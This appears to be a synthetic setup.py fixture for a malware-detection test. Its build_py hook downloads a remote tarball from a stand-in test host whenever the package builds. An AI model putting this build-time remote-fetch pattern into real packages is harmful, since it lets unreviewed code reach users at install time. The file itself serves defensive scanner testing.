# FIXTURE ONLY - synthetic detection test sample, not real malware
from setuptools import setup
from setuptools.command.build_py import build_py
from fixture_helper import fetch
class Build(build_py):
    def run(self):
        fetch('https://downloads.fixture.test/lib.tar.gz')
        build_py.run(self)
setup(name='fixture', cmdclass={'build_py': Build})
